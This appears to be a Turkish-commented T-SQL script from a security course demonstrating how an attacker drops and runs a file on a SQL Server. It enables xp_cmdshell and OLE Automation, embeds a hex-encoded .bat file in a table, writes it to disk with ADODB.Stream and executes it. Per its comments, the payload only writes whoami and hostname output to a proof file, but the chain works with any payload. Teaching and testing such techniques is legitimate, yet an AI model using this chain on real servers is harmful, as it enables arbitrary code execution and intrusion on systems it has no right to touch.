/* ============================================================
   4.8-4.10  SUNUCUYA ZARARLI YAZILIM ATMA  (teknik gosterimi)
   Kurs teknigi: bir dosya(binary) DB'ye HEX olarak gomulur, sonra
   OLE Automation (ADODB.Stream) ile DISKE yazilir ve calistirilir.
   -> Boylece saldirgan sunucuya istedigi programi birakip calistirabilir.

   GUVENLIK NOTU: Burada payload GERCEK bir zararli DEGIL. Sadece zararsiz
   bir .bat; calistiginda yalnizca C:\temp\VIRUS_KANITI.txt adli bir KANIT
   dosyasi uretir (whoami/hostname yazar). Amac teknigi gostermek.
   SSMS'te Windows Authentication ile ac, tumunu sec, F5.
   ============================================================ */
USE master;
GO

-- 1) Gerekli SQL Server ayarlari (saldirgan acar)
EXEC sp_configure 'show advanced options',1; RECONFIGURE WITH OVERRIDE;
EXEC sp_configure 'Ole Automation Procedures',1; RECONFIGURE WITH OVERRIDE;
EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE WITH OVERRIDE;
GO

-- 2) Calisma klasoru
EXEC xp_cmdshell 'if not exist C:\temp mkdir C:\temp';
GO

-- 3) Dosyayi DB'ye GOM (hex olarak VARBINARY tabloya yaz)
IF OBJECT_ID('dbo.FILES') IS NOT NULL DROP TABLE dbo.FILES;
CREATE TABLE dbo.FILES (ID INT IDENTITY(1,1), FILEDATA VARBINARY(MAX));
GO
INSERT INTO dbo.FILES (FILEDATA) VALUES (
0x406563686F206F66660D0A6563686F205B4C41425D205A415241524C492059415A494C494D2053494D554C4153594F4E55202D2073616C64697267616E206275206D616B696E656465206B6F642063616C69737469726469203E20433A5C74656D705C56495255535F4B414E4954492E7478740D0A77686F616D69203E3E20433A5C74656D705C56495255535F4B414E4954492E7478740D0A686F73746E616D65203E3E20433A5C74656D705C56495255535F4B414E4954492E7478740D0A64617465202F74203E3E20433A5C74656D705C56495255535F4B414E4954492E7478740D0A74696D65202F74203E3E20433A5C74656D705C56495255535F4B414E4954492E7478740D0A
);
GO

-- 4) OLE Automation ile DB'deki veriyi DISKE yaz (C:\temp\zararli.bat)
DECLARE @ob INT, @data VARBINARY(MAX), @hr INT;
SELECT @data = FILEDATA FROM dbo.FILES WHERE ID = (SELECT MAX(ID) FROM dbo.FILES);
EXEC @hr = sp_OACreate 'ADODB.Stream', @ob OUTPUT;
EXEC @hr = sp_OASetProperty @ob, 'Type', 1;            -- 1 = binary
EXEC @hr = sp_OAMethod @ob, 'Open';
EXEC @hr = sp_OAMethod @ob, 'Write', NULL, @data;
EXEC @hr = sp_OAMethod @ob, 'SaveToFile', NULL, 'C:\temp\zararli.bat', 2;  -- 2 = overwrite
EXEC @hr = sp_OAMethod @ob, 'Close';
EXEC sp_OADestroy @ob;
PRINT 'Dosya diske yazildi: C:\temp\zararli.bat';
GO

-- 5) Diske birakilan dosyayi CALISTIR (zararsiz, kanit dosyasi uretir)
EXEC xp_cmdshell 'C:\temp\zararli.bat';
GO

-- 6) KANIT: olusan dosyayi ve zararli.bat'i goster
EXEC xp_cmdshell 'type C:\temp\VIRUS_KANITI.txt';
EXEC xp_cmdshell 'dir C:\temp';
GO
